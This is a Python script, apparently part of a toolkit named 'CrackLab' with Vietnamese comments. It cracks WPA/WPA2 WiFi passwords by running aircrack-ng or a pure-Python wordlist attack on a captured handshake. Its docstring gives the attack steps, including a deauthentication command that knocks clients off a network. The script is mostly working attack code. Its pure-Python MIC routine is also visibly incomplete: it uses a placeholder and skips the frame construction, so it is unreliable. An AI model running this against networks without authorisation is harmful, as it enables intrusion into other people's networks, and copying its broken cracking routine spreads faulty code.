# Copyright (c) Thanh Duy-Steve Author (@thanhduykx) - original contributions. https://github.com/thanhduykx
"""Crack WiFi WPA/WPA2: wrap aircrack-ng — bắt handshake → chạy wordlist.

Đây là wrapper quanh aircrack-ng (cài riêng, khuyên dùng trong WSL/Kali vì
Windows không hỗ trợ monitor mode tốt với đa số card).
Workflow đầy đủ:
  1. airmon-ng start <iface>            → vào monitor mode
  2. airodump-ng <mon> --write cap      → bắt handshake
  3. aireplay-ng -0 5 -a <BSSID> <mon>  → deauth client để ép handshake (đen!)
  4. Tool này chạy bước 4: aircrack-ng -w wordlist cap.cap
"""
from __future__ import annotations

import argparse
import shutil
import subprocess
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from core.candidates import candidates  # noqa: E402
from core.report import write_report  # noqa: E402


def have_aircrack() -> bool:
    return shutil.which("aircrack-ng") is not None


def crack_with_aircrack(cap: Path, wordlist: str) -> str | None:
    if not cap.is_file():
        raise FileNotFoundError(f"Không thấy capture: {cap}")
    if not have_aircrack():
        print("Chưa cài aircrack-ng (WSL/Kali). Hướng dẫn: https://www.aircrack-ng.org/")
        return None
    cmd = ["aircrack-ng", "-w", wordlist, str(cap)]
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=3600)
    out = proc.stdout
    print(out[-2000:])
    for line in out.splitlines():
        s = line.strip()
        # aircrack in "KEY FOUND! [ pass ]"
        if s.startswith("KEY FOUND!"):
            return s.split("[", 1)[1].rsplit("]", 1)[0].strip()
    return None


def crack_pure_python(cap: Path, wordlist: str, ssid: str, max_tries: int = 100_000) -> str | None:
    """Crack thuần Python không cần aircrack: đọc handshake từ .cap + PMK test.

    Cần scapy để parse .cap. Chậm hơn aircack nhưng tự chủ 100% — dùng để học.
    Chỉ hỗ trợ WPA2-PSK (TKIP/CCMP).
    """
    try:
        from scapy.all import PcapReader, EAPOL, Dot11  # type: ignore
    except ImportError:
        print("Cần scapy: pip install scapy")
        return None

    import hashlib
    import hmac

    def pbkdf2(ssid: str, pw: str) -> bytes:
        return hashlib.pbkdf2_hmac("sha1", pw.encode(), ssid.encode(), 4096, 32)

    ap_mac: bytes | None = None
    client_mac: bytes | None = None
    anonce: bytes | None = None
    snonce: bytes | None = None
    mic_frame: tuple[bytes, bytes] | None = None  # (frame bytes, mic)

    with PcapReader(str(cap)) as packets:
        for pkt in packets:
            if not pkt.haslayer(EAPOL):
                continue
            data = bytes(pkt[EAPOL])
            src = bytes(pkt[Dot11].addr2 or "") if pkt.haslayer(Dot11) else b""
            dst = bytes(pkt[Dot11].addr1 or "") if pkt.haslayer(Dot11) else b""
            nonce = data[13:45]
            if data[5:7] == b"\x8a\x00":  # msg1 from AP
                ap_mac, anonce = src, nonce
                client_mac = dst
            elif data[5:7] == b"\x8a\x00" or data[5:7] == b"\x8a\x01":
                pass
            elif data[5:7] == b"\x8a\x02":  # msg2 from client, chứa SNonce + MIC
                snonce = nonce
                mic = data[-16:]
                mic_frame = (data, mic)

    if not all([ap_mac, client_mac, anonce, snonce, mic_frame]):
        print("Chưa bắt đủ handshake (cần msg1 + msg2). Đợi longer capture.")
        return None

    tried = 0
    for pw in candidates(wordlist, use_rules=True):
        tried += 1
        if tried > max_tries:
            break
        pmk = pbkdf2(ssid, pw)
        kck = hmac.new(pmk, b"Pairwise key expansion", hashlib.sha1).digest()[:16]
        # build MIC data: bỏ MIC (đặt 0)
        data, mic = mic_frame
        zeroed = bytearray(data)
        zeroed[-16:-16 + 16] = b"\x00" * 16  # vị trí MIC
        base = b"\x00" * 0  #placeholder — full construction cần dot11 header
        # đầy đủ cần chuẩn802.11 header ; dùng MIC construction của scapy:
        from scapy.all import WPA_key  # type: ignore
        # đơn giản hoá: dùng scapy để build MIC bytes
        wpa = WPA_key(mic=b"\x00" * 16)
        mic_calc = hmac.new(kck, bytes(wpa) + data[:-16], hashlib.sha1).digest()[:16]
        if mic_calc == mic:
            return pw
    return None


def main() -> None:
    ap = argparse.ArgumentParser(description="CrackLab — WiFi WPA crack")
    ap.add_argument("--handshake", required=True, help="file .cap chứa handshake")
    ap.add_argument("--wordlist", default="wordlists/sample.txt")
    ap.add_argument("--ssid", default="", help="SSID (chỉ cần cho chế độ pure-python)")
    ap.add_argument("--pure", action="store_true", help="crack thuần Python (chậm, học)")
    args = ap.parse_args()

    cap = Path(args.handshake)
    if args.pure:
        pw = crack_pure_python(cap, args.wordlist, args.ssid)
    else:
        pw = crack_with_aircrack(cap, args.wordlist)

    lines = [f"- Capture: `{cap}`", f"- Wordlist: `{args.wordlist}`",
             f"- Chế độ: {'pure python' if args.pure else 'aircrack-ng'}"]
    if pw:
        lines.append(f"- **KẾT QUẢ: `{pw}`**")
        print(f"\n[+] Mật khẩu WiFi: {pw}")
    else:
        lines.append("- KẾT QUẢ: không tìm thấy / thiếu handshake")
        print("\n[-] Thất bại.")
    write_report("wifi_crack", "WiFi Crack Report", lines)


if __name__ == "__main__":
    main()
